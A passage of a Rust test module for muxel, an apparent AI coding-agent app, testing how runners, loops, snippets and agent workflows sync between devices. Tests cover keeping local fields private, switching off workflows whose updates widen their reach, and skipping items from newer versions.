                content: LoopContent {
                    prompt: sanitize(&l.prompt),
                    preset: preset(&l.preset_name),
                    auto_mode_presses: l.auto_mode_presses,
                    schedule: l.schedule,
                    post_run: l.post_run,
                },
            })
            .collect(),
        workflows: team_workflows(items),
        ..ParsedLibrary::default()
    }
}

#[cfg(test)]
mod tests {
    use super::{
        APPEARANCE_ID, Applied, Carry, Collection, LoopItem, Resolver, RunnerItem,
        UNRESOLVED_PRESET, WORKFLOW_ITEM_VERSION, WorkflowChainItem, WorkflowCommandItem,
        WorkflowItem, WorkflowReviewItem, WorkflowStepItem, apply, extract, team_library,
    };
    use crate::workflow::{
        ChainTrigger, ChainWhen, CommandSlot, CommandStep, DayMask, Isolation, OnPass, ReviewStep,
        StepAgent, TimeOfDay, Trigger, Workflow, WorkflowSchedule,
    };
    use crate::{AgentPreset, Loop, Settings};
    use serde_json::{Value, json};
    use std::collections::HashMap;
    use uuid::Uuid;

    fn preset(name: &str, id: u128) -> AgentPreset {
        let mut p = AgentPreset::claude();
        p.name = name.into();
        p.id = Uuid::from_u128(id);
        p
    }

    #[test]
    fn runner_travels_by_preset_name() {
        let presets_a = [preset("Claude", 1)];
        let presets_b = [preset("Claude", 99)];
        let carry = HashMap::new();
        let mut a = Settings::default();
        a.runners.truncate(0);
        let mut r = crate::Runner::defaults().remove(0);
        r.preset_id = Some(Uuid::from_u128(1));
        a.runners.push(r.clone());
        let ra = Resolver {
            presets: &presets_a,
            projects: &[],
            carry: &carry,
        };
        let items = extract(&a, &ra, &[Collection::Runners]);
        let item: RunnerItem = serde_json::from_value(items[0].data.clone()).unwrap();
        assert_eq!(item.preset_name.as_deref(), Some("Claude"));

        let mut b = Settings::default();
        b.runners.clear();
        let rb = Resolver {
            presets: &presets_b,
            projects: &[],
            carry: &carry,
        };
        apply(
            &mut b,
            &rb,
            Collection::Runners,
            r.id,
            Some(&items[0].data),
            &|_| false,
        )
        .unwrap();
        assert_eq!(b.runners[0].preset_id, Some(Uuid::from_u128(99)));
    }

    #[test]
    fn a_default_runner_is_the_item_it_was_before_placement() {
        let carry = HashMap::new();
        let r = Resolver {
            presets: &[],
            projects: &[],
            carry: &carry,
        };
        let id = Uuid::from_u128(5);
        let old = json!({
            "name": "x",
            "preset_name": null,
            "auto_mode_presses": 1,
            "prompt": "p",
        });
        let mut s = Settings::default();
        s.runners.clear();
        apply(&mut s, &r, Collection::Runners, id, Some(&old), &|_| false).unwrap();
        assert_eq!(extract(&s, &r, &[Collection::Runners])[0].data, old);

        // Anything else travels, and going back to the defaults does too.
        s.runners[0].placement = crate::RunnerPlacement::Tab;
        s.runners[0].require_input = true;
        let set = extract(&s, &r, &[Collection::Runners])[0].data.clone();
        assert_eq!(set["placement"], "tab");
        assert_eq!(set["require_input"], true);
        apply(&mut s, &r, Collection::Runners, id, Some(&old), &|_| true).unwrap();
        assert!(s.runners[0].placement.is_default());
        assert!(!s.runners[0].require_input);
    }

    #[test]
    fn unresolved_preset_is_flagged_and_carried() {
        let carry = HashMap::new();
        let r = Resolver {
            presets: &[],
            projects: &[],
            carry: &carry,
        };
        let mut s = Settings::default();
        s.runners.clear();
        let data = serde_json::to_value(RunnerItem {
            name: "x".into(),
            preset_name: Some("Gone".into()),
            auto_mode_presses: 0,
            prompt: String::new(),
            placement: crate::RunnerPlacement::default(),
            require_input: false,
        })
        .unwrap();
        let id = Uuid::from_u128(5);
        let out = apply(&mut s, &r, Collection::Runners, id, Some(&data), &|_| false).unwrap();
        assert_eq!(s.runners[0].preset_id, Some(UNRESOLVED_PRESET));
        let carry_map = HashMap::from([(id, out.carry.clone().unwrap())]);
        let r = Resolver {
            presets: &[],
            projects: &[],
            carry: &carry_map,
        };
        // Pushing it back re-emits the name rather than erasing it.
        let back = extract(&s, &r, &[Collection::Runners]);
        let item: RunnerItem = serde_json::from_value(back[0].data.clone()).unwrap();
        assert_eq!(item.preset_name.as_deref(), Some("Gone"));
    }

    #[test]
    fn pulled_loop_arrives_off_and_updates_keep_local_choice() {
        let presets = [preset("Claude", 1)];
        let project = Uuid::from_u128(42);
        let projects = [(project, "git:github.com/o/r".to_string())];
        let carry = HashMap::new();
        let r = Resolver {
            presets: &presets,
            projects: &projects,
            carry: &carry,
        };
        let id = Uuid::from_u128(9);
        let data = serde_json::to_value(LoopItem {
            name: "nightly".into(),
            preset_name: Some("Claude".into()),
            project_key: Some("git:github.com/o/r".into()),
            auto_mode_presses: 0,
            prompt: "p".into(),
            schedule: Default::default(),
            post_run: Default::default(),
        })
        .unwrap();
        let mut s = Settings::default();
        let out = apply(&mut s, &r, Collection::Loops, id, Some(&data), &|_| false).unwrap();
        assert!(out.new_loop_off);
        assert!(!s.loops[0].enabled);
        assert_eq!(s.loops[0].project_id, project);
        s.loops[0].enabled = true;
        s.loops[0].last_run = Some(123);
        let out = apply(&mut s, &r, Collection::Loops, id, Some(&data), &|_| true).unwrap();
        assert!(!out.new_loop_off);
        assert!(s.loops[0].enabled);
        assert_eq!(s.loops[0].last_run, Some(123));
    }

    #[test]
    fn loop_with_unknown_project_never_arms_and_carries_key() {
        let carry = HashMap::new();
        let presets = [preset("Claude", 1)];
        let r = Resolver {
            presets: &presets,
            projects: &[],
            carry: &carry,
        };
        let id = Uuid::from_u128(9);
        let data = serde_json::to_value(LoopItem {
            name: "n".into(),
            preset_name: Some("Claude".into()),
            project_key: Some("git:example.com/x".into()),
            auto_mode_presses: 0,
            prompt: String::new(),
            schedule: Default::default(),
            post_run: Default::default(),
        })
        .unwrap();
        let mut s = Settings::default();
        let out = apply(&mut s, &r, Collection::Loops, id, Some(&data), &|_| false).unwrap();
        assert_eq!(s.loops[0].project_id, Uuid::nil());
        assert_eq!(
            out.carry,
            Some(Carry {
                preset_name: None,
                project_key: Some("git:example.com/x".into())
            })
        );
    }

    #[test]
    fn seeded_builtins_are_adopted_not_duplicated() {
        let carry = HashMap::new();
        let r = Resolver {
            presets: &[],
            projects: &[],
            carry: &carry,
        };
        let a = Settings::default();
        let mut b = Settings::default();
        assert!(!b.snippets.is_empty());
        let items = extract(&a, &r, &[Collection::Snippets]);
        for it in &items {
            apply(
                &mut b,
                &r,
                Collection::Snippets,
                it.id,
                Some(&it.data),
                &|_| false,
            )
            .unwrap();
        }
        assert_eq!(a.snippets.len(), b.snippets.len());
        let ids_a: Vec<_> = a.snippets.iter().map(|s| s.id).collect();
        let ids_b: Vec<_> = b.snippets.iter().map(|s| s.id).collect();
        assert_eq!(ids_a, ids_b);

        // An item that was already synced is never adopted away: it stays and
        // the remote one is added beside it.
        let mut c = Settings::default();
        let before = c.snippets.len();
        let it = &items[0];
        apply(
            &mut c,
            &r,
            Collection::Snippets,
            it.id,
            Some(&it.data),
            &|_| true,
        )
        .unwrap();
        assert_eq!(c.snippets.len(), before + 1);

        // A customized copy with the same name is kept, not replaced.
        let mut d = Settings::default();
        d.snippets[0].text = "my own words".into();
        let n = d.snippets.len();
        apply(
            &mut d,
            &r,
            Collection::Snippets,
            items[0].id,
            Some(&items[0].data),
            &|_| false,
        )
        .unwrap();
        assert_eq!(d.snippets.len(), n + 1);
        assert!(d.snippets.iter().any(|s| s.text == "my own words"));
    }

    #[test]
    fn delete_and_appearance() {
        let carry = HashMap::new();
        let r = Resolver {
            presets: &[],
            projects: &[],
            carry: &carry,
        };
        let mut s = Settings::default();
        let l = Loop::new("x", Uuid::nil());
        let id = l.id;
        s.loops.push(l);
        let out = apply(&mut s, &r, Collection::Loops, id, None, &|_| true).unwrap();
        assert!(out.changed && s.loops.is_empty());

        let other = Settings {
            theme: "Nord".into(),
            font_size: 17.0,
            ..Default::default()
        };
        let it = extract(&other, &r, &[Collection::Appearance]);
        assert_eq!(it[0].id, APPEARANCE_ID);
        apply(
            &mut s,
            &r,
            Collection::Appearance,
            APPEARANCE_ID,
            Some(&it[0].data),
            &|_| true,
        )
        .unwrap();
        assert_eq!(s.theme, "Nord");
        assert_eq!(s.font_size, 17.0);
    }

    #[test]
    fn team_items_become_a_clean_library_section() {
        use serde_json::json;
        use std::collections::BTreeMap;
        let (a, b, c) = (Uuid::from_u128(1), Uuid::from_u128(2), Uuid::from_u128(3));
        let mut items = BTreeMap::new();
        items.insert(
            "snippets".to_string(),
            vec![
                (b, json!({"name": "deploy", "text": "make deploy-b"})),
                (a, json!({"name": "deploy", "text": "make deploy-a\r\n"})),
                (c, json!({"name": " \u{0007} ", "text": "nameless"})),
            ],
        );
        items.insert(
            "runners".to_string(),
            vec![(
                a,
                json!({"name": "Review", "preset_name": "  ", "prompt": "review\u{200B}"}),
            )],
        );
        items.insert(
            "loops".to_string(),
            vec![
                (
                    a,
                    json!({"name": "zeta", "preset_name": "Claude", "prompt": "p"}),
                ),
                (b, json!({"name": "Alpha", "prompt": "q"})),
                (c, json!({"no_name": true})),
            ],
        );
        let lib = team_library(&items);
        assert_eq!(lib.snippets.len(), 1);
        assert_eq!(lib.snippets[0].text, "make deploy-a\n", "lowest id wins");
        assert_eq!(
            lib.runners[0].content.preset, None,
            "blank preset = toolbar's"
        );
        assert_eq!(lib.runners[0].content.prompt, "review");
        let names: Vec<_> = lib.loops.iter().map(|l| l.name.as_str()).collect();
        assert_eq!(names, ["Alpha", "zeta"]);
        assert_eq!(lib.loops[1].content.preset.as_deref(), Some("Claude"));
    }

    // --- workflows ---

    const PROJECT_KEY: &str = "git:github.com/o/widgets#apps/web";

    fn id(n: u128) -> Uuid {
        Uuid::from_u128(n)
    }

    /// Claude, Codex and Gemini with ids `base + 1..=3`.
    fn three_presets(base: u128) -> [AgentPreset; 3] {
        [
            preset("Claude", base + 1),
            preset("Codex", base + 2),
            preset("Gemini", base + 3),
        ]
    }

    fn resolver<'a>(
        presets: &'a [AgentPreset],
        projects: &'a [(Uuid, String)],
        carry: &'a HashMap<Uuid, Carry>,
    ) -> Resolver<'a> {
        Resolver {
            presets,
            projects,
            carry,
        }
    }

    fn agent(preset: u128, model: Option<&str>, effort: Option<&str>, presses: u8) -> StepAgent {
        StepAgent {
            preset_id: Some(id(preset)),
            preset_name: None,
            model: model.map(str::to_string),
            effort: effort.map(str::to_string),
            auto_mode_presses: presses,
        }
    }

    /// Every setting a workflow has, on the presets `three_presets(preset_base)`.
    fn full_workflow(preset_base: u128, project: Uuid) -> Workflow {
        let mut w = Workflow::new("Nightly fixer", project);
        w.id = id(0x77);
        w.project_name = "Widgets".into();
        w.prompt = "Fix the flaky test.".into();
        w.author = agent(preset_base + 1, Some("opus"), Some("high"), 2);
        w.reviews = vec![
            ReviewStep {
                id: id(0xa1),
                name: "Codex pass".into(),
                agent: agent(preset_base + 2, Some("gpt-5"), None, 1),
                prompt: "Review the diff.".into(),
            },
            ReviewStep {
                id: id(0xa2),
                name: "Gemini pass".into(),
                agent: agent(preset_base + 3, None, Some("low"), 0),
                prompt: "Look again.".into(),
            },
        ];
        w.max_fix_rounds = 3;
        w.isolation = Isolation::Worktree;
        w.schedule = WorkflowSchedule {
            trigger: Trigger::At {
                times: vec![
                    TimeOfDay {
                        hour: 2,
                        minute: 30,
                    },
                    TimeOfDay {
                        hour: 14,
                        minute: 0,
                    },
                ],
            },
            days: DayMask::WEEKDAYS,
        };
        w.only_when_changed = true;
        w.max_runs_per_day = 4;
        w.step_timeout_minutes = 45;
        w.on_pass = OnPass::DraftPr;
        w.task_on_changes = true;
        w.after = Some(ChainTrigger {
            workflow_id: id(0x78),
            when: ChainWhen::Passed,
        });
        w.keep_panes = true;
        w.enabled = true;
        w
    }

    /// A workflow that can do no more than the least: a worktree, no pull
    /// request, no task, an author on Claude and a review on Codex.
    fn plain_workflow(preset_base: u128, project: Uuid) -> Workflow {
        let mut w = Workflow::new("Plain", project);
        w.id = id(0x55);
        w.prompt = "Tidy up.".into();
        w.author = agent(preset_base + 1, None, None, 0);
        w.reviews = vec![ReviewStep {
            id: id(0xb1),
            name: "Review".into(),
            agent: agent(preset_base + 2, None, None, 0),
            prompt: "Check it.".into(),
        }];
        w
    }

    /// The one item `w` becomes.
    fn wire(w: &Workflow, r: &Resolver) -> Value {
        let mut s = Settings::default();
        s.workflows.push(w.clone());
        let items = extract(&s, r, &[Collection::Workflows]);
        assert_eq!(items.len(), 1);
        assert_eq!(items[0].collection, Collection::Workflows);
        assert_eq!(items[0].id, w.id);
        items.into_iter().next().unwrap().data
    }

    fn apply_workflow(s: &mut Settings, r: &Resolver, wid: Uuid, data: &Value) -> Applied {
        apply(s, r, Collection::Workflows, wid, Some(data), &|_| false).unwrap()
    }

    /// A named change to make to an item.
    type Edit = (&'static str, fn(&mut WorkflowItem));

    /// `data` with `change` made to the item it holds.
    fn edited(data: &Value, change: impl FnOnce(&mut WorkflowItem)) -> Value {
        let mut item: WorkflowItem = serde_json::from_value(data.clone()).unwrap();
        change(&mut item);
        serde_json::to_value(item).unwrap()
    }

    #[test]
    fn a_full_workflow_goes_through_an_item_to_an_equal_one() {
        let presets = three_presets(0);
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let carry = HashMap::new();
        let r = resolver(&presets, &projects, &carry);
        let w = full_workflow(0, id(42));
        let mut a = Settings::default();
        a.workflows.push(w.clone());

        let items = extract(&a, &r, &[Collection::Workflows]);
        assert_eq!(items.len(), 1);
        assert_eq!(
            (items[0].collection, items[0].id),
            (Collection::Workflows, w.id)
        );
        let data = &items[0].data;
        assert_eq!(data["v"], 1);
        assert_eq!(data["project_key"], PROJECT_KEY);
        // Nothing local leaves the computer.
        let text = data.to_string();
        for local in [
            "enabled",
            "project_id",
            "project_name",
            "preset_id",
            "last_run",
            "\"id\":\"00000000-0000-0000-0000-000000000077\"",
        ] {
            assert!(!text.contains(local), "{local} must not be sent: {text}");
        }
        for preset in ["Claude", "Codex", "Gemini"] {
            assert!(text.contains(preset), "{preset} is sent by name");
        }

        let mut b = Settings::default();
        let out = apply_workflow(&mut b, &r, w.id, data);
        assert!(out.changed && out.new_workflow_off && !out.workflow_switched_off);
        assert_eq!(out.carry, None, "workflows never use the carry table");
        assert_eq!(b.workflows.len(), 1);
        assert!(!b.workflows[0].enabled);
        let mut got = b.workflows[0].clone();
        assert_eq!(
            got.project_name, "",
            "a project that is here is named by it"
        );
        got.enabled = true;
        got.project_name = w.project_name.clone();
        assert_eq!(got, w);
        // Unchanged going back out.
        assert_eq!(&wire(&b.workflows[0], &r), data);
    }

    #[test]
    fn workflow_presets_travel_per_step_by_name_and_are_never_erased() {
        // Device A has all three agents; device B has other ids and no Gemini.
        let a_presets = three_presets(100);
        let b_presets = [preset("Claude", 11), preset("Codex", 12)];
        let carry = HashMap::new();
        let ra = resolver(&a_presets, &[], &carry);
        let rb = resolver(&b_presets, &[], &carry);
        let w = full_workflow(100, Uuid::nil());
        let data = wire(&w, &ra);
        let steps: Vec<_> = {
            let item: WorkflowItem = serde_json::from_value(data.clone()).unwrap();
            std::iter::once(item.author.preset_name)
                .chain(item.reviews.into_iter().map(|r| r.agent.preset_name))
                .collect()
        };
        assert_eq!(
            steps,
            [
                Some("Claude".to_string()),
                Some("Codex".to_string()),
                Some("Gemini".to_string())
            ]
        );

        let mut b = Settings::default();
        let out = apply_workflow(&mut b, &rb, w.id, &data);
        assert_eq!(out.carry, None);
        let got = &b.workflows[0];
        assert_eq!(got.author.preset_id, Some(id(11)));
        assert_eq!(got.author.preset_name, None);
        assert_eq!(got.reviews[0].agent.preset_id, Some(id(12)));
        assert_eq!(got.reviews[0].agent.preset_name, None);
        assert_eq!(got.reviews[1].agent.preset_id, Some(UNRESOLVED_PRESET));
        assert_eq!(got.reviews[1].agent.preset_name.as_deref(), Some("Gemini"));
        // The rest of each step came along with it.
        assert_eq!(got.author.model.as_deref(), Some("opus"));
        assert_eq!(got.author.effort.as_deref(), Some("high"));
        assert_eq!(got.author.auto_mode_presses, 2);
        assert_eq!(got.reviews[0].agent.model.as_deref(), Some("gpt-5"));
        assert_eq!(got.reviews[0].agent.auto_mode_presses, 1);
        assert_eq!(got.reviews[1].agent.effort.as_deref(), Some("low"));
        assert_eq!(got.reviews[0].id, id(0xa1), "review ids are kept as sent");
        assert_eq!(got.reviews[1].id, id(0xa2));

        // B pushes exactly what A sent: it cannot erase Gemini for the others.
        assert_eq!(wire(&b.workflows[0], &rb), data);

        // Not even after the review steps are reordered or one is removed.
        let sent_reviews = |data: &Value| -> Vec<(String, Option<String>)> {
            let item: WorkflowItem = serde_json::from_value(data.clone()).unwrap();
            item.reviews
                .into_iter()
                .map(|r| (r.name, r.agent.preset_name))
                .collect()
        };
        let gemini = ("Gemini pass".to_string(), Some("Gemini".to_string()));
        let codex = ("Codex pass".to_string(), Some("Codex".to_string()));
        b.workflows[0].reviews.reverse();
        assert_eq!(
            sent_reviews(&wire(&b.workflows[0], &rb)),
            [gemini.clone(), codex.clone()]
        );
        b.workflows[0].reviews.remove(1);
        assert_eq!(
            sent_reviews(&wire(&b.workflows[0], &rb)),
            std::slice::from_ref(&gemini)
        );
        b.workflows[0].reviews.clear();
        let item: WorkflowItem = serde_json::from_value(wire(&b.workflows[0], &rb)).unwrap();
        assert!(item.reviews.is_empty());
        assert_eq!(item.author.preset_name.as_deref(), Some("Claude"));

        // The author step is as good as a review step.
        let mut b = Settings::default();
        let mut w2 = full_workflow(100, Uuid::nil());
        w2.author.preset_id = Some(id(103));
        let data2 = wire(&w2, &ra);
        apply_workflow(&mut b, &rb, w2.id, &data2);
        assert_eq!(b.workflows[0].author.preset_id, Some(UNRESOLVED_PRESET));
        assert_eq!(b.workflows[0].author.preset_name.as_deref(), Some("Gemini"));
        assert_eq!(wire(&b.workflows[0], &rb), data2);
    }

    #[test]
    fn choosing_a_preset_replaces_the_name_a_step_was_keeping() {
        let b_presets = [preset("Claude", 11), preset("Codex", 12)];
        let carry = HashMap::new();
        let rb = resolver(&b_presets, &[], &carry);
        let mut w = plain_workflow(10, Uuid::nil());
        w.author = StepAgent {
            preset_id: Some(UNRESOLVED_PRESET),
            preset_name: Some("Gemini".into()),
            ..StepAgent::default()
        };
        let item: WorkflowItem = serde_json::from_value(wire(&w, &rb)).unwrap();
        assert_eq!(item.author.preset_name.as_deref(), Some("Gemini"));
        // The owner picks Codex here: the live name is the one that is sent,
        // whatever the step still has stored.
        w.author.preset_id = Some(id(12));
        let item: WorkflowItem = serde_json::from_value(wire(&w, &rb)).unwrap();
        assert_eq!(item.author.preset_name.as_deref(), Some("Codex"));
        // A step with no agent sends none.
        w.author = StepAgent::default();
        let item: WorkflowItem = serde_json::from_value(wire(&w, &rb)).unwrap();
        assert_eq!(item.author.preset_name, None);
    }

    #[test]
    fn a_preset_name_matches_loosely_as_loops_do() {
        let presets = [preset("Claude", 1)];
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut w = plain_workflow(0, Uuid::nil());
        w.reviews.clear();
        let data = edited(&wire(&w, &r), |i| {
            i.author.preset_name = Some("claude".into());
        });
        let mut s = Settings::default();
        apply_workflow(&mut s, &r, w.id, &data);
        assert_eq!(s.workflows[0].author.preset_id, Some(id(1)));
        assert_eq!(s.workflows[0].author.preset_name, None);
    }

    #[test]
    fn an_unknown_project_keeps_its_key_and_is_sent_again_unchanged() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let a_projects = [(id(42), PROJECT_KEY.to_string())];
        let ra = resolver(&presets, &a_projects, &carry);
        let w = full_workflow(0, id(42));
        let data = wire(&w, &ra);
        assert_eq!(data["project_key"], PROJECT_KEY);

        // Device B has no such project.
        let rb = resolver(&presets, &[], &carry);
        let mut b = Settings::default();
        let out = apply_workflow(&mut b, &rb, w.id, &data);
        let got = &b.workflows[0];
        assert_eq!(got.project_id, Uuid::nil());
        assert_eq!(got.project_key.as_deref(), Some(PROJECT_KEY));
        assert_eq!(got.project_name, "widgets#apps/web");
        assert!(!got.enabled && out.new_workflow_off);
        assert_eq!(out.carry, None);
        assert_eq!(wire(got, &rb), data, "the key goes out again as it came");

        // Once the project is here, the next update resolves it and drops the
        // key; the name stays what the device has.
        let b_projects = [(id(7), PROJECT_KEY.to_string())];
        let rb2 = resolver(&presets, &b_projects, &carry);
        apply_workflow(&mut b, &rb2, w.id, &data);
        let got = &b.workflows[0];
        assert_eq!(got.project_id, id(7));
        assert_eq!(got.project_key, None);
        assert_eq!(got.project_name, "widgets#apps/web");
        assert_eq!(wire(got, &rb2), data, "and the key comes from the project");
    }

    #[test]
    fn a_known_project_resolves_and_drops_the_key() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(7), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let mut w = full_workflow(0, id(99));
        w.project_key = Some("stale:key".into());
        // Its project isn't here, so what it kept is sent.
        assert_eq!(wire(&w, &r)["project_key"], "stale:key");
        // Its project is here, so the project's key is sent, not the kept one.
        w.project_id = id(7);
        assert_eq!(wire(&w, &r)["project_key"], PROJECT_KEY);
        // A workflow with no project and no key sends none.
        w.project_id = Uuid::nil();
        w.project_key = None;
        assert!(wire(&w, &r).get("project_key").is_none());

        let data = wire(&full_workflow(0, id(7)), &r);
        let mut b = Settings::default();
        apply_workflow(&mut b, &r, id(0x77), &data);
        assert_eq!(b.workflows[0].project_id, id(7));
        assert_eq!(b.workflows[0].project_key, None);
    }

    #[test]
    fn an_unresolved_project_keeps_the_one_the_device_had() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(7), "name:mine".to_string())];
        let r = resolver(&presets, &projects, &carry);
        let mut s = Settings::default();
        let mut local = plain_workflow(0, id(7));
        local.project_name = "Mine".into();
        local.enabled = true;
        s.workflows.push(local.clone());
        let data = edited(&wire(&local, &r), |i| {
            i.project_key = Some("git:example.com/elsewhere".into());
        });
        let out = apply_workflow(&mut s, &r, local.id, &data);
        let got = &s.workflows[0];
        assert_eq!(got.project_id, id(7), "the device's own choice stays");
        assert_eq!(got.project_name, "Mine");
        assert_eq!(
            got.project_key.as_deref(),
            Some("git:example.com/elsewhere")
        );
        assert!(got.enabled, "it still has a project to run in");
        assert!(!out.workflow_switched_off && !out.new_workflow_off);
        // The local project is the one that is sent while it is here, and
        // the key that was sent once it is gone.
        assert_eq!(wire(got, &r)["project_key"], "name:mine");
        let gone = resolver(&presets, &[], &carry);
        assert_eq!(wire(got, &gone)["project_key"], "git:example.com/elsewhere");
    }

    #[test]
    fn a_new_workflow_arrives_off_and_says_so() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let w = full_workflow(0, id(42));
        assert!(w.enabled, "the sender has it on");
        let data = wire(&w, &r);
        let mut s = Settings::default();
        let out = apply_workflow(&mut s, &r, w.id, &data);
        assert!(out.new_workflow_off && out.changed && !out.workflow_switched_off);
        assert!(!s.workflows[0].enabled);
        // It is new only once.
        let out = apply_workflow(&mut s, &r, w.id, &data);
        assert!(!out.new_workflow_off && !out.workflow_switched_off);
        assert_eq!(s.workflows.len(), 1);
    }

    #[test]
    fn an_update_that_only_edits_text_and_schedule_keeps_a_workflow_on() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let w = plain_workflow(0, id(42));
        let data = wire(&w, &r);
        let mut s = Settings::default();
        apply_workflow(&mut s, &r, w.id, &data);
        s.workflows[0].enabled = true;

        let harmless: [Edit; 11] = [
            ("prompt", |i| i.prompt = "Do something else.".into()),
            ("name", |i| i.name = "Renamed".into()),
            ("schedule", |i| {
                i.schedule = WorkflowSchedule {
                    trigger: Trigger::EveryHours { hours: 6 },
                    days: DayMask::WEEKDAYS,
                };
            }),
            ("limits", |i| {
                i.max_runs_per_day = 9;
                i.step_timeout_minutes = 120;
                i.only_when_changed = true;
            }),
            ("fix rounds", |i| i.max_fix_rounds = 4),
            ("keep panes", |i| i.keep_panes = true),
            ("model", |i| i.author.model = Some("opus".into())),
            ("effort", |i| {
                i.reviews[0].agent.effort = Some("high".into())
            }),
            ("review prompt", |i| i.reviews[0].prompt = "Be kind.".into()),
            ("chain", |i| {
                i.after = Some(WorkflowChainItem {
                    workflow_id: Uuid::from_u128(0x99),
                    when: ChainWhen::Passed,
                });
            }),
            ("reordered steps", |i| {
                i.reviews.push(WorkflowReviewItem {
                    id: Uuid::from_u128(0xb2),
                    name: "Again".into(),
                    agent: WorkflowStepItem {
                        preset_name: Some("Codex".into()),
                        ..WorkflowStepItem::default()
                    },
                    prompt: "Once more.".into(),
                });
            }),
        ];
        for (what, change) in harmless {
            let before = s.workflows[0].clone();
            let out = apply_workflow(&mut s, &r, w.id, &edited(&data, change));
            assert!(
                s.workflows[0].enabled,
                "{what} must not switch the workflow off"
            );
            assert!(out.changed && !out.workflow_switched_off && !out.new_workflow_off);
            assert_ne!(s.workflows[0], before, "{what} should have landed");
        }
    }

    #[test]
    fn an_update_that_widens_reach_switches_a_workflow_off() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [
            (id(42), PROJECT_KEY.to_string()),
            (id(43), "name:other".to_string()),
        ];
        let r = resolver(&presets, &projects, &carry);
        let w = plain_workflow(0, id(42));
        let data = wire(&w, &r);

        let widening: [Edit; 7] = [
            ("in place", |i| i.isolation = Isolation::InPlace),
            ("draft pr", |i| i.on_pass = OnPass::DraftPr),
            ("task on changes", |i| i.task_on_changes = true),
            ("author agent", |i| {
                i.author.preset_name = Some("Gemini".into());
            }),
            ("review presses", |i| {
                i.reviews[0].agent.auto_mode_presses = 3
            }),
            ("author presses", |i| i.author.auto_mode_presses = 1),
            ("other project", |i| {
                i.project_key = Some("name:other".into())
            }),
        ];
        for (what, change) in widening {
            let mut s = Settings::default();
            apply_workflow(&mut s, &r, w.id, &data);
            s.workflows[0].enabled = true;
            let out = apply_workflow(&mut s, &r, w.id, &edited(&data, change));
            assert!(
                !s.workflows[0].enabled,
                "{what} must switch the workflow off"
            );
            assert!(
                out.workflow_switched_off && out.changed && !out.new_workflow_off,
                "{what}"
            );
        }

        // While it is off there is nothing to switch off: neither flag is set,
        // and it stays off however it changes.
        for (what, change) in widening {
            let mut s = Settings::default();
            apply_workflow(&mut s, &r, w.id, &data);
            let out = apply_workflow(&mut s, &r, w.id, &edited(&data, change));
            assert!(!s.workflows[0].enabled, "{what}");
            assert!(
                !out.workflow_switched_off && !out.new_workflow_off && out.changed,
                "{what}"
            );
        }
    }

    #[test]
    fn a_workflow_whose_project_is_not_here_is_switched_off() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        // It was on, with no project at all.
        let mut local = plain_workflow(0, Uuid::nil());
        local.enabled = true;
        let mut s = Settings::default();
        s.workflows.push(local.clone());
        let data = edited(&wire(&local, &r), |i| {
            i.project_key = Some("git:example.com/x".into());
        });
        let out = apply_workflow(&mut s, &r, local.id, &data);
        assert!(!s.workflows[0].enabled);
        assert!(out.workflow_switched_off && !out.new_workflow_off);
        assert_eq!(s.workflows[0].project_id, Uuid::nil());

        // The same item, sent with no key at all, is the same.
        s.workflows[0].enabled = true;
        let data = edited(&data, |i| i.project_key = None);
        let out = apply_workflow(&mut s, &r, local.id, &data);
        assert!(!s.workflows[0].enabled && out.workflow_switched_off);
    }

    #[test]
    fn a_pulled_deletion_removes_the_workflow_and_says_so() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let r = resolver(&presets, &[], &carry);
        let mut s = Settings::default();
        let keep = plain_workflow(0, Uuid::nil());
        let mut gone = full_workflow(0, Uuid::nil());
        gone.id = id(0x1234);
        s.workflows = vec![keep.clone(), gone.clone()];

        let out = apply(&mut s, &r, Collection::Workflows, gone.id, None, &|_| true).unwrap();
        assert!(
            out.changed,
            "a deletion that reports nothing is pushed back"
        );
        assert_eq!(s.workflows, std::slice::from_ref(&keep));
        // Deleting what isn't here changes nothing.
        let out = apply(&mut s, &r, Collection::Workflows, gone.id, None, &|_| true).unwrap();
        assert!(!out.changed);
        assert_eq!(s.workflows, std::slice::from_ref(&keep));
        // Another collection's id is not a workflow's.
        let out = apply(&mut s, &r, Collection::Loops, keep.id, None, &|_| true).unwrap();
        assert!(!out.changed);
        assert_eq!(s.workflows, std::slice::from_ref(&keep));
        // And an enabled one goes too.
        s.workflows[0].enabled = true;
        let out = apply(&mut s, &r, Collection::Workflows, keep.id, None, &|_| true).unwrap();
        assert!(out.changed && s.workflows.is_empty());
        assert!(!out.workflow_switched_off && !out.new_workflow_off);
    }

    #[test]
    fn an_item_from_a_newer_muxel_is_never_converted() {
        let presets = three_presets(0);
        let carry = HashMap::new();
        let projects = [(id(42), PROJECT_KEY.to_string())];
        let r = resolver(&presets, &projects, &carry);
        let local = plain_workflow(0, id(42));
        // Version 2 may have changed what any field means, so it is never read
        // past its version: its shape here is not even this version's.
        let newer = json!({
            "v": 2,
            "name": "From the future",
            "schedule": "weekly on fridays",
            "reviews": {"not": "a list"},
            "project_key": PROJECT_KEY,
        });

        // Skipping it is reported, and is all that is: no other flag is set.
        let skipped = Applied {
            too_new: true,
            ..Applied::default()
        };

        // A copy that is off is left exactly as it is.
        let mut s = Settings::default();
        s.workflows.push(local.clone());
        let out = apply_workflow(&mut s, &r, local.id, &newer);
        assert_eq!(out, skipped);
        assert_eq!(s.workflows, std::slice::from_ref(&local));

        // A copy that is on is switched off, and only that.
        let mut on = local.clone();
        on.enabled = true;
        let mut s = Settings::default();
        s.workflows.push(on.clone());
        let out = apply_workflow(&mut s, &r, local.id, &newer);
        assert!(out.changed && out.workflow_switched_off && !out.new_workflow_off);
        assert!(out.too_new);
        assert_eq!(out.carry, None);
        assert_eq!(s.workflows, std::slice::from_ref(&local));

        // With no copy, nothing is added.
        let mut s = Settings::default();
        let out = apply_workflow(&mut s, &r, local.id, &newer);
        assert_eq!(out, skipped);
